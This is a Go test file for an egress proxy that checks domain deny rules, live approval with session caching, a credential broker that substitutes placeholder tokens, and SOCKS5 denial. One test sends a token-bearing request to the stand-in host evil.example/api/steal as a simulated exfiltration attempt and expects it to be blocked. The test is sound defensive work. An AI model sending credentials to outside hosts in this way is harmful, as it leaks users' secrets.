package egress

import (
	"context"
	"io"
	"net"
	"net/http"
	"net/http/httptest"
	"net/url"
	"strings"
	"sync/atomic"
	"testing"
	"time"
)

func startTestEgressService(t *testing.T, cfg Config, approve ApproveFunc) *Service {
	t.Helper()
	svc := NewService(cfg, approve)
	ctx, cancel := context.WithCancel(context.Background())
	t.Cleanup(cancel)
	go func() { _ = svc.Serve(ctx) }()

	deadline := time.Now().Add(2 * time.Second)
	for time.Now().Before(deadline) {
		if svc.HTTPProxyURL() != "" && svc.SOCKSProxyURL() != "" {
			return svc
		}
		time.Sleep(10 * time.Millisecond)
	}
	t.Fatal("egress proxy did not bind listeners in time")
	return nil
}

func TestEgressDomainPolicyAndLiveApproval(t *testing.T) {
	t.Parallel()

	upstream := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, _ *http.Request) {
		_, _ = w.Write([]byte("UPSTREAM_OK"))
	}))
	t.Cleanup(upstream.Close)

	var askCalls atomic.Int32
	svc := startTestEgressService(t, Config{
		Enabled:       true,
		DefaultPolicy: DecisionAsk,
		DomainRules: []DomainRule{
			{Pattern: "denied.example", Effect: DecisionDeny},
		},
	}, func(_ context.Context, host, _ string) (Decision, error) {
		askCalls.Add(1)
		if host == "127.0.0.1" {
			return DecisionAllow, nil
		}
		return DecisionDeny, nil
	})

	proxyURL, _ := url.Parse(svc.HTTPProxyURL())
	client := &http.Client{
		Transport: &http.Transport{Proxy: http.ProxyURL(proxyURL)},
		Timeout:   3 * time.Second,
	}

	// Denied domain fails with 403 without calling approver.
	resp, err := client.Get("http://denied.example/test")
	if err != nil {
		t.Fatalf("denied GET error: %v", err)
	}
	_ = resp.Body.Close()
	if resp.StatusCode != http.StatusForbidden {
		t.Fatalf("denied domain status = %d, want 403", resp.StatusCode)
	}

	// Ask domain calls approver once, then caches session approval.
	for i := range 2 {
		r, gErr := client.Get(upstream.URL)
		if gErr != nil {
			t.Fatalf("approved GET #%d: %v", i, gErr)
		}
		body, _ := io.ReadAll(r.Body)
		_ = r.Body.Close()
		if r.StatusCode != http.StatusOK || string(body) != "UPSTREAM_OK" {
			t.Fatalf("approved GET #%d status=%d body=%q", i, r.StatusCode, string(body))
		}
	}
	if got := askCalls.Load(); got != 1 {
		t.Fatalf("approver called %d times, want 1 (session-cached)", got)
	}
}

func TestEgressCredentialBrokerSubstitutesAuthorizedAndBlocksExfiltration(t *testing.T) {
	t.Parallel()

	var seenAuth atomic.Value
	upstream := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		seenAuth.Store(r.Header.Get("Authorization"))
		_, _ = w.Write([]byte("OK"))
	}))
	t.Cleanup(upstream.Close)
	u, _ := url.Parse(upstream.URL)
	upstreamHost := u.Hostname()

	svc := startTestEgressService(t, Config{
		Enabled:       true,
		DefaultPolicy: DecisionAllow,
		Credentials: []CredentialRule{
			{
				Name:           "github",
				EnvName:        "GITHUB_TOKEN",
				Secret:         "ghp_real_super_secret_token_987654321",
				AllowedHosts:   []string{upstreamHost},
				AllowedMethods: []string{"GET"},
				AllowedPaths:   []string{"/api/"},
			},
		},
	}, nil)

	var placeholder string
	for _, kv := range svc.ShellEnv() {
		if strings.HasPrefix(kv, "GITHUB_TOKEN=") {
			placeholder = strings.TrimPrefix(kv, "GITHUB_TOKEN=")
		}
	}
	if !strings.HasPrefix(placeholder, "PINE_BROKER_GITHUB_TOKEN_") {
		t.Fatalf("unexpected broker placeholder: %q", placeholder)
	}

	proxyURL, _ := url.Parse(svc.HTTPProxyURL())
	client := &http.Client{
		Transport: &http.Transport{Proxy: http.ProxyURL(proxyURL)},
		Timeout:   3 * time.Second,
	}

	// 1. Authorized host + method + path -> substituted with real secret.
	reqOK, _ := http.NewRequest(http.MethodGet, upstream.URL+"/api/repos", nil)
	reqOK.Header.Set("Authorization", "Bearer "+placeholder)
	respOK, err := client.Do(reqOK)
	if err != nil {
		t.Fatalf("authorized broker request: %v", err)
	}
	_ = respOK.Body.Close()
	if respOK.StatusCode != http.StatusOK {
		t.Fatalf("authorized status = %d, want 200", respOK.StatusCode)
	}
	if got, _ := seenAuth.Load().(string); got != "Bearer ghp_real_super_secret_token_987654321" {
		t.Fatalf("upstream saw Authorization=%q, want substituted real token", got)
	}

	// 2. Unauthorized path -> blocked with 403.
	reqBadPath, _ := http.NewRequest(http.MethodGet, upstream.URL+"/other", nil)
	reqBadPath.Header.Set("Authorization", "Bearer "+placeholder)
	respBadPath, err := client.Do(reqBadPath)
	if err != nil {
		t.Fatalf("unauthorized path request: %v", err)
	}
	_ = respBadPath.Body.Close()
	if respBadPath.StatusCode != http.StatusForbidden {
		t.Fatalf("unauthorized path status = %d, want 403", respBadPath.StatusCode)
	}

	// 3. Unauthorized host (exfiltration attempt) -> blocked with 403.
	reqExfil, _ := http.NewRequest(http.MethodGet, "http://evil.example/api/steal", nil)
	reqExfil.Header.Set("Authorization", "Bearer "+placeholder)
	respExfil, err := client.Do(reqExfil)
	if err != nil {
		t.Fatalf("exfil request: %v", err)
	}
	_ = respExfil.Body.Close()
	if respExfil.StatusCode != http.StatusForbidden {
		t.Fatalf("exfiltration status = %d, want 403", respExfil.StatusCode)
	}
}

func TestEgressSOCKS5Policy(t *testing.T) {
	t.Parallel()

	svc := startTestEgressService(t, Config{
		Enabled:       true,
		DefaultPolicy: DecisionDeny,
	}, nil)

	addr := strings.TrimPrefix(svc.SOCKSProxyURL(), "socks5://")
	conn, err := net.DialTimeout("tcp", addr, 2*time.Second)
	if err != nil {
		t.Fatalf("dial socks5: %v", err)
	}
	defer func() { _ = conn.Close() }()

	// Greeting
	_, _ = conn.Write([]byte{0x05, 0x01, 0x00})
	var resp [2]byte
	if _, err := io.ReadFull(conn, resp[:]); err != nil || resp[0] != 0x05 || resp[1] != 0x00 {
		t.Fatalf("socks5 greeting failed: %v %x", err, resp)
	}
	// Connect to example.com:80 (denied)
	host := "example.com"
	req := append([]byte{0x05, 0x01, 0x00, 0x03, byte(len(host))}, []byte(host)...)
	req = append(req, 0x00, 0x50)
	_, _ = conn.Write(req)
	var reply [10]byte
	if _, err := io.ReadFull(conn, reply[:]); err != nil {
		t.Fatalf("socks5 reply read: %v", err)
	}
	if reply[1] != 0x02 {
		t.Fatalf("socks5 reply code = 0x%02x, want 0x02 (not allowed by ruleset)", reply[1])
	}
}
